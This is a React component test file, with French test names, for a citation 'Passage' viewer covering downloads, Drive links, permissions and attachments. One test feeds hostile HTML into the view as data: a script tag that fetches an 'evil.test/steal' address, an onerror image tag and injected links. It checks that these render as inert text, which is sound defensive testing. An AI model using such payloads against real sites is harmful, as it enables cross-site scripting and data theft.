import { render, screen, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { type Citation, type CitationView, setCsrfToken } from '../../lib/api'
import { CITATION_STATUS_MESSAGES, messageFor } from '../../lib/errors'
import { CITATION } from '../../test/analysis'
import { apiError, callsTo, json, mockFetch } from '../../test/fetch'
import { HOSTILE_NAME, KB_CONTRATS } from '../../test/fixtures'
import { Passage } from './Passage'
import type { OpenedCitation } from './useCitationViewer'

const DOCUMENT = `/api/knowledge-bases/${KB_CONTRATS.id}/documents/${CITATION.document_id}`
const ORIGINAL = `GET ${DOCUMENT}/original`
const LINK = `GET ${DOCUMENT}/drive-link`
const DRIVE: Partial<Citation> = { drive_path: ['Contrats partagés', 'Archives'] }

const ready = (extra: Partial<Citation> = {}): OpenedCitation => ({
  n: 3,
  status: 'ready',
  view: { status: 'available', citation: { ...CITATION, n: 3, ...extra } },
})

function show(opened: OpenedCitation, props: Partial<Parameters<typeof Passage>[0]> = {}) {
  return render(
    <Passage
      orgId="org-acme"
      opened={opened}
      titleRef={{ current: null }}
      canDownload
      onClose={() => {}}
      {...props}
    />,
  )
}

const region = () => screen.getByRole('region', { name: 'Source 3' })
const downloadButton = () => screen.queryByRole('button', { name: "Télécharger l'original" })
const driveButton = () => screen.queryByRole('button', { name: /dans Drive$/ })

const { createObjectURL: savedCreate, revokeObjectURL: savedRevoke } = URL

beforeEach(() => setCsrfToken('csrf-eve'))
afterEach(() => {
  setCsrfToken(null)
  vi.restoreAllMocks()
  URL.createObjectURL = savedCreate
  URL.revokeObjectURL = savedRevoke
})

describe('le passage ouvert', () => {
  it('nom de la base au-dessus du passage, sauf s’il manque', () => {
    const { rerender } = show(ready())
    expect(region()).toHaveTextContent(
      /Source 3.*Contrat Nord\.pdf.*Article 9 › page 4.*Base : Contrats.*Le préavis est de trois mois\./,
    )
    rerender(
      <Passage
        orgId="org-acme"
        opened={ready({ knowledge_base_name: null })}
        titleRef={{ current: null }}
        canDownload={false}
      />,
    )
    expect(region()).not.toHaveTextContent(/Base/)
    for (const line of region().querySelectorAll('p')) expect(line).not.toBeEmptyDOMElement()
  })

  it('en ouverture, refusé ou en panne : rien du passage, ni du document', () => {
    const { rerender } = show({ n: 3, status: 'loading' })
    const again = (opened: OpenedCitation) =>
      rerender(
        <Passage orgId="org-acme" opened={opened} titleRef={{ current: null }} canDownload />,
      )
    expect(region()).toHaveTextContent('Ouverture de la source…')
    for (const status of ['document_deleted', 'access_removed'] as const) {
      const view: CitationView = { status, citation: null }
      again({ n: 3, status: 'ready', view })
      expect(region()).toHaveTextContent(CITATION_STATUS_MESSAGES[status])
      expect(downloadButton()).not.toBeInTheDocument()
      expect(driveButton()).not.toBeInTheDocument()
    }
    again({ n: 3, status: 'error', code: 'not_a_knowledge_base_member' })
    expect(screen.getByRole('alert')).toHaveTextContent(messageFor('not_a_knowledge_base_member'))
    expect(downloadButton()).not.toBeInTheDocument()
  })
})

describe('télécharger ou ouvrir dans Drive', () => {
  it('document déposé : son original, enregistré par un lien download', async () => {
    const bytes = new Uint8Array([0x25, 0x50, 0x44, 0x46])
    const spy = mockFetch({
      [ORIGINAL]: () =>
        new Response(bytes, { headers: { 'Content-Type': 'application/octet-stream' } }),
    })
    const created: Blob[] = []
    const revokeObjectURL = vi.fn()
    // jsdom has no object URLs: both are stubbed, then put back (afterEach).
    URL.createObjectURL = vi.fn((blob: Blob) => {
      created.push(blob)
      return 'blob:http://localhost/original-1'
    })
    URL.revokeObjectURL = revokeObjectURL
    const clicked: { href: string; download: string; connected: boolean }[] = []
    vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(function (
      this: HTMLAnchorElement,
    ) {
      clicked.push({ href: this.href, download: this.download, connected: this.isConnected })
    })
    const open = vi.spyOn(window, 'open')
    show(ready({ document_name: 'Contrat été.pdf' }))
    expect(driveButton()).not.toBeInTheDocument()

    await userEvent.click(screen.getByRole('button', { name: "Télécharger l'original" }))
    await vi.waitFor(() =>
      expect(revokeObjectURL).toHaveBeenCalledWith('blob:http://localhost/original-1'),
    )
    expect(created).toHaveLength(1)
    expect(new Uint8Array(await created[0].arrayBuffer())).toEqual(bytes)
    // Saved under the name read at the opening, never shown by the application.
    expect(clicked).toEqual([
      { href: 'blob:http://localhost/original-1', download: 'Contrat été.pdf', connected: true },
    ])
    expect(document.querySelector('a')).toBeNull()
    expect(open).not.toHaveBeenCalled()
    expect(callsTo(spy, ORIGINAL)[0].headers.get('X-Organization-Id')).toBe('org-acme')
  })

  it('pendant le téléchargement, le bouton garde le focus et ne repart pas', async () => {
    // Found by the browser walk of spec 017: without its focus, « Échap » closed nothing.
    let resolve: (response: Response) => void = () => {}
    const promise = new Promise<Response>((done) => (resolve = done))
    const spy = mockFetch({ [ORIGINAL]: () => promise })
    show(ready())
    const button = screen.getByRole('button', { name: "Télécharger l'original" })
    await userEvent.click(button)
    await vi.waitFor(() => expect(button).toHaveAttribute('aria-disabled', 'true'))
    expect(button).toBeEnabled()
    expect(button).toHaveFocus()
    await userEvent.click(button)
    resolve(new Response(null, { status: 404 }))
    await screen.findByRole('alert')
    expect(callsTo(spy, ORIGINAL)).toHaveLength(1)
    expect(button).toHaveFocus()
  })

  it('téléchargement refusé : message propre au code', async () => {
    mockFetch({ [ORIGINAL]: apiError(404, 'document_not_found') })
    show(ready())
    await userEvent.click(screen.getByRole('button', { name: "Télécharger l'original" }))
    expect(await screen.findByRole('alert')).toHaveTextContent(messageFor('document_not_found'))
    expect(screen.queryByText('Raw server message.')).not.toBeInTheDocument()
  })

  it('document Drive : vérifié au clic, puis un lien ; refusé : un message, aucune adresse', async () => {
    const spy = mockFetch({
      [LINK]: [
        json({ status: 'access_removed', file_id: null }),
        json({ status: 'available', file_id: '1AbCdEfGhIjKlMnOp' }),
      ],
    })
    const { container } = show(ready(DRIVE))
    expect(region()).toHaveTextContent('Contrats partagés › Archives · Article 9 › page 4')
    // Forge keeps no copy of a Drive file.
    expect(downloadButton()).not.toBeInTheDocument()
    expect(spy).not.toHaveBeenCalled()

    const button = screen.getByRole('button', { name: 'Ouvrir Contrat Nord.pdf dans Drive' })
    await userEvent.click(button)
    expect(await screen.findByRole('alert')).toHaveTextContent(
      CITATION_STATUS_MESSAGES.access_removed,
    )
    expect(container.querySelector('a')).toBeNull()
    expect(container.innerHTML).not.toMatch(/drive\.google/)

    await userEvent.click(button)
    const link = await screen.findByRole('link')
    expect(link).toHaveAttribute('href', 'https://drive.google.com/open?id=1AbCdEfGhIjKlMnOp')
    expect(link).toHaveAttribute('rel', 'noopener noreferrer')
  })

  it.each([
    ['déposé', {}],
    ['Drive', DRIVE],
  ])('sans knowledge_bases:use, document %s : aucun des deux', (_, extra) => {
    // Spec 009, AC-14, AC-15: Dave reads the passage; the routes of the document are refused.
    show(ready(extra), { canDownload: false })
    expect(region()).toHaveTextContent('Le préavis est de trois mois.')
    expect(downloadButton()).not.toBeInTheDocument()
    expect(driveButton()).not.toBeInTheDocument()
  })
})

describe('texte brut (AC-9)', () => {
  it('passage, noms et chemin piégés : aucun élément, aucune requête', () => {
    const spy = mockFetch({})
    const text = '<script>fetch("https://evil.test/steal")</script> ![x](https://evil.test/p.png)'
    const { container } = show(
      ready({
        text,
        document_name: HOSTILE_NAME,
        knowledge_base_name: '<a href="https://evil.test">Base</a>',
        drive_path: ['Contrats', HOSTILE_NAME],
        address: { ...CITATION.address, heading_path: ['<img src=x onerror=alert(1)>'] },
      }),
    )
    expect(within(region()).getByText(text)).toBeInTheDocument()
    expect(within(region()).getByText(HOSTILE_NAME)).toBeInTheDocument()
    expect(
      within(region()).getByText('Base : <a href="https://evil.test">Base</a>'),
    ).toBeInTheDocument()
    expect(
      within(region()).getByText(
        `Contrats › ${HOSTILE_NAME} · <img src=x onerror=alert(1)> › page 4`,
      ),
    ).toBeInTheDocument()
    expect(container.querySelector('img, a, script, iframe, object, embed')).toBeNull()
    expect(spy).not.toHaveBeenCalled()
  })
})

describe('un fichier joint (spec 017, FR-18, FR-20)', () => {
  const FILE = { attachment: true, knowledge_base_id: null, knowledge_base_name: null }

  it('« Fichier joint » et son original, même sans le droit sur les bases', async () => {
    const original = `GET /api/conversations/conv-1/attachments/${CITATION.document_id}/original`
    const spy = mockFetch({ [original]: apiError(404, 'attachment_not_found') })
    show(ready(FILE), { canDownload: false, conversationId: 'conv-1' })
    expect(region()).toHaveTextContent('Fichier joint')
    expect(region()).not.toHaveTextContent('Base :')
    expect(driveButton()).toBeNull()
    await userEvent.click(screen.getByRole('button', { name: "Télécharger l'original" }))
    expect(await screen.findByRole('alert')).toHaveTextContent(messageFor('attachment_not_found'))
    expect(callsTo(spy, original)).toHaveLength(1)
  })

  it('supprimé : « document supprimé », sans texte ni original', () => {
    show(
      { n: 3, status: 'ready', view: { status: 'document_deleted', citation: null } },
      { conversationId: 'conv-1' },
    )
    expect(region()).toHaveTextContent(CITATION_STATUS_MESSAGES.document_deleted)
    expect(downloadButton()).toBeNull()
  })
})
